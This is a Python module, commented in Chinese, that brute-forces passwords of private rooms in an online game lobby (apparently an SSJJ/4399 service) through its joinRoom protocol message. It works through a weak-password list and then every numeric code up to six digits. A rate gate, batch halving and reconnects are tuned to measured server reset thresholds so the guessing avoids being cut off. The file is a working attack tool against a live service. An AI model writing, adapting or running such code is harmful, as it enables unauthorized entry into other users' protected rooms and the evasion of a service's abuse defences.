# -*- coding: utf-8 -*-
"""密码房爆破后端（无界面依赖）。

原理见 docs/SSJJ_PROTOCOL_KB.md §16：
    joinRoom [roomId, password]
      错 → callBackEnterRoomPasswordFalse
      对 → callBackJoinRoom [1, RoomInfo]
    回包无回显、无序号，必须顺序发/顺序收；频道会异步推送
    callBackAddRoom / callBackDeleteRoom 等事件，**不能计入 join 槽位**。
"""
from __future__ import annotations

import sys
import time
from pathlib import Path

_ROOT = Path(__file__).resolve().parents[1]
if str(_ROOT) not in sys.path:
    sys.path.insert(0, str(_ROOT))


def _pc(name):
    """延迟导入 protocol_client 里的符号。"""
    mod = __import__("protocol_client." + name, fromlist=["*"])
    return mod


COMMON = [
    "555", "123456", "000000", "111111", "666666", "888888", "123123", "520520",
    "112233", "121212", "123321", "147258", "159357", "000001", "123456789",
    "1", "2", "3", "6", "8", "9", "00", "11", "22", "66", "88", "99",
    "123", "321", "456", "789", "000", "111", "222", "333", "444", "777",
    "999", "5555", "0000", "1111", "6666", "8888", "1234", "4321",
    "5201314", "1314520", "7758258", "woaini", "abc123", "qwer1234",
]

JOIN_OK = "callBackJoinRoom"
JOIN_BAD = "callBackEnterRoomPasswordFalse"

MODE_LABELS = {
    "all": "全部（常用 → 1~5 位 → 6 位）",
    "common": "仅常用弱口令",
    "short": "常用 + 1~5 位纯数字",
    "numeric6": "仅 6 位纯数字",
}


def gen_candidates(mode: str):
    """返回 (总数, 生成器)。顺序：常用 → 1~5 位 → 6 位。"""
    if mode == "common":
        return len(COMMON), iter(COMMON)
    if mode == "short":
        def it_short():
            for s in COMMON:
                yield s
            for n in range(1, 6):
                lo = 0 if n == 1 else 10 ** (n - 1)
                for v in range(lo, 10 ** n):
                    yield str(v).zfill(n)
        return len(COMMON) + sum(10 ** n for n in range(1, 6)), it_short()
    if mode == "numeric6":
        def it6():
            for v in range(1_000_000):
                yield "%06d" % v
        return 1_000_000, it6()

    def it_all():
        for s in COMMON:
            yield s
        for n in range(1, 6):
            lo = 0 if n == 1 else 10 ** (n - 1)
            for v in range(lo, 10 ** n):
                yield str(v).zfill(n)
        for v in range(1_000_000):
            yield "%06d" % v
    return len(COMMON) + sum(10 ** n for n in range(1, 6)) + 1_000_000, it_all()


def _session(username, password, sid, server_name):
    session = _pc("session")
    page = session.fetch_lobby_page(username, password, sid)
    lobby = session.LobbySession(page, server_name=server_name)
    lobby.connect()
    return lobby


def _enter_channel(lobby, channel, log, retries=4):
    session = _pc("session")
    for i in range(retries):
        try:
            lobby.ensure_channel(channel)
            return True
        except Exception as exc:  # noqa: BLE001
            log("频道 {} 暂不可用（{}），重试 {}/{}".format(
                channel, type(exc).__name__, i + 1, retries))
            time.sleep(1.5)
    return False


def locate_room(lobby, channel, display_id, log):
    """在指定频道里按 displayId 找房，返回 room dict（含 roomId/isEncrypt 等）。"""
    try:
        rows = lobby.list_channel_rooms(channel)
    except Exception as exc:  # noqa: BLE001
        log("读取房间列表失败：{}".format(type(exc).__name__))
        return None
    for r in rows:
        if isinstance(r, dict) and str(r.get("roomDisplayId")) == str(display_id):
            return dict(r)
    return None


def crack(*, username, password, sid=5, server_name="联通二区", channel=82,
          display_id=None, room_id=None, mode="all", batch=8, delay=0.0,
          reconnect_every=700, max_rate=80, lobby_in=None,
          stop_event=None, log=print, progress=None):
    """执行爆破。返回 dict：{ok, password, room, reason, tried}。

    速率参数实测依据（KB §16.4，2026-12-12 真实密码房压测）：
      2210 req/s → 800 请求即 RST；714 → 950；165 → 990；
      60 req/s → 2732 请求/45s 无异常；30 → 3000 请求/99s 无异常。
    因此默认 batch=8 + max_rate=80（req/s）——既避免单批突发过大，也把
    长期速率压在安全线内，从而把「主动重连」从必需降级为兜底。
    """
    from threading import Event
    stop_event = stop_event or Event()
    session = _pc("session")
    _send = session._send
    _await = session._await
    LobbyError = session.LobbyError
    read_packet = _pc("lobby_probe").read_packet
    decode_apc = _pc("amf3").decode_apc

    def _log(msg):
        try:
            log(msg)
        except Exception:
            pass

    lobby = None
    own_lobby = lobby_in is None      # 自建会话才由本函数负责关闭
    try:
        if lobby_in is not None:
            # 复用外部传进来的共享会话：4399 单点登录下，这里再登一次会把
            # 用户「一键启动」的会话踢掉，所以必须共用同一个 LobbySession。
            lobby = lobby_in
            _log("复用已登录的大厅会话（不再重复登录）")
        else:
            _log("登录 {}（sid={}）…".format(username, sid))
            lobby = _session(username, password, sid, server_name)
        if not _enter_channel(lobby, channel, _log):
            return {"ok": False, "reason": "频道不可用", "password": None, "room": None, "tried": 0}

        room = None
        if display_id is not None:
            room = locate_room(lobby, channel, display_id, _log)
            if not room:
                _log("按房号 {} 未在频道 {} 定位到房间（可能已解散/换房），回退到 roomId={}".format(
                    display_id, channel, room_id))
        if not room and room_id:
            # 只给了 roomId 时，用频道列表补齐房间信息（尤其 isEncrypt），
            # 否则下面会因缺字段被误判成「该房没有密码」。
            room = None
            try:
                rows2 = lobby.list_channel_rooms(channel)
                match = next((r for r in rows2
                              if int(r.get("roomId") or 0) == int(room_id)), None)
                if match:
                    room = dict(match)
            except Exception:
                room = None
            if not room:
                room = {"roomId": int(room_id), "isEncrypt": True}
        if not room:
            extra = ""
            try:
                rows = lobby.list_channel_rooms(channel)
                big = sorted([dict(x) for x in rows if isinstance(x, dict)],
                             key=lambda z: -(int(z.get("accessNumber") or 0)))[:5]
                extra = "；当前大房：" + "、".join(
                    "{}({}/{})".format(x.get("roomDisplayId"), x.get("accessNumber"),
                                       x.get("limitNumber")) for x in big)
            except Exception:
                pass
            return {"ok": False, "reason": "找不到房间" + extra, "password": None, "room": None, "tried": 0}

        rid = int(room.get("roomId") or 0)
        enc = str(room.get("isEncrypt"))
        _log("目标 roomId={} displayId={} 加密={} 人数={}/{}".format(
            rid, room.get("roomDisplayId"), enc, room.get("accessNumber"),
            room.get("limitNumber")))
        if enc not in ("True", "true", "1"):
            return {"ok": False, "reason": "该房没有密码", "password": None, "room": room, "tried": 0}

        total, cand = gen_candidates(mode)
        _log("候选模式={} 总数={} 批量={} 间隔={}s 主动重连={}".format(
            MODE_LABELS.get(mode, mode), total, batch, delay, reconnect_every))

        tried = 0
        since_conn = 0
        cur_batch = max(1, int(batch))
        base_batch = cur_batch
        ok_streak = 0
        t0 = time.time()

        while tried < total:
            if stop_event.is_set():
                return {"ok": False, "reason": "已停止", "password": None, "room": room, "tried": tried}
            pw_list = []
            for _ in range(cur_batch):
                try:
                    pw_list.append(next(cand))
                except StopIteration:
                    break
            if not pw_list:
                break

            retry = 0
            handled = False
            while retry < 3 and not handled:
                lobby.channel.settimeout(0.05)
                try:
                    for pw in pw_list:
                        _send(lobby.channel, "joinRoom", [rid, pw])
                except Exception as exc:  # noqa: BLE001
                    _log("发送中断（{}），重连重试整批".format(type(exc).__name__))
                    lobby._drop_channel("reconnect")
                    time.sleep(0.4)
                    if not _enter_channel(lobby, channel, _log, retries=2):
                        return {"ok": False, "reason": "频道断开", "password": None,
                                "room": room, "tried": tried}
                    cur_batch = max(1, cur_batch // 2)
                    retry += 1
                    continue

                idx = 0
                failed = False
                lobby.channel.settimeout(6.0)
                while idx < len(pw_list):
                    try:
                        msg = decode_apc(read_packet(lobby.channel))
                    except Exception as exc:  # noqa: BLE001
                        _log("读取中断（{}）已收 {}/{}，重连重试整批".format(
                            type(exc).__name__, idx, len(pw_list)))
                        failed = True
                        break
                    fn = msg.get("functionName")
                    if fn == JOIN_OK:
                        ps = msg.get("parameters") or []
                        if ps and ps[0] == 1:
                            return {"ok": True, "password": pw_list[idx], "room": room, "tried": tried}
                    elif fn == JOIN_BAD:
                        pass
                    elif fn == "callBackRoomNotExist":
                        return {"ok": False, "reason": "房间已解散", "password": None,
                                "room": room, "tried": tried}
                    elif fn in ("callBackRoomFull", "callBackRoomBlackUser"):
                        return {"ok": False, "reason": "房间满员或被拉黑：{}".format(fn),
                                "password": None, "room": room, "tried": tried}
                    else:
                        try:
                            lobby._handle_channel_push(msg)
                        except Exception:
                            pass
                        continue
                    idx += 1

                if failed:
                    lobby._drop_channel("reconnect")
                    time.sleep(0.4)
                    if not _enter_channel(lobby, channel, _log, retries=2):
                        return {"ok": False, "reason": "频道断开", "password": None,
                                "room": room, "tried": tried}
                    cur_batch = max(1, cur_batch // 2)
                    retry += 1
                    continue

                handled = True

            if not handled:
                return {"ok": False, "reason": "连续失败，已中止", "password": None,
                        "room": room, "tried": tried}

            tried += len(pw_list)
            since_conn += len(pw_list)
            ok_streak += 1
            if ok_streak >= 8 and cur_batch < base_batch:
                cur_batch = min(base_batch, cur_batch * 2)
                ok_streak = 0
            if reconnect_every and since_conn >= reconnect_every:
                try:
                    lobby._drop_channel("proactive")
                    time.sleep(0.15)
                    lobby.ensure_channel(channel)
                except Exception:
                    pass
                since_conn = 0

            el = time.time() - t0
            rate = tried / el if el > 0 else 0
            eta = (total - tried) / rate / 60 if rate > 0 else 0
            if progress is not None:
                try:
                    progress(tried, total, rate, eta)
                except Exception:
                    pass
            if delay:
                time.sleep(delay)

            # 速率闸门：把长期速率精确压在 max_rate 以内。实测 >165 req/s 时约
            # 800~1000 个请求就被服务端 RST，而 ≤60 req/s 可连续跑几千请求。
            # 闸门只补足差值，不拖慢本来就没跑满的情况。
            if max_rate and max_rate > 0:
                expect = tried / float(max_rate)
                actual = time.time() - t0
                if actual < expect:
                    time.sleep(min(expect - actual, 0.5))

        return {"ok": False, "reason": "候选跑完未命中", "password": None, "room": room, "tried": tried}
    except Exception as exc:  # noqa: BLE001
        import traceback
        _log("[异常] " + traceback.format_exc(limit=3))
        return {"ok": False, "reason": "异常：{}".format(exc), "password": None,
                "room": None, "tried": 0}
    finally:
        if lobby is not None:
            # 共享会话（lobby_in 传入）归调用方所有：这里只退房，不 close，
            # 否则会把用户的「一键启动」会话一起杀掉。
            try:
                if not own_lobby or getattr(lobby, "joined_room", False):
                    lobby.leave_room()
            except Exception:
                pass
            if own_lobby:
                try:
                    lobby.close()
                except Exception:
                    pass
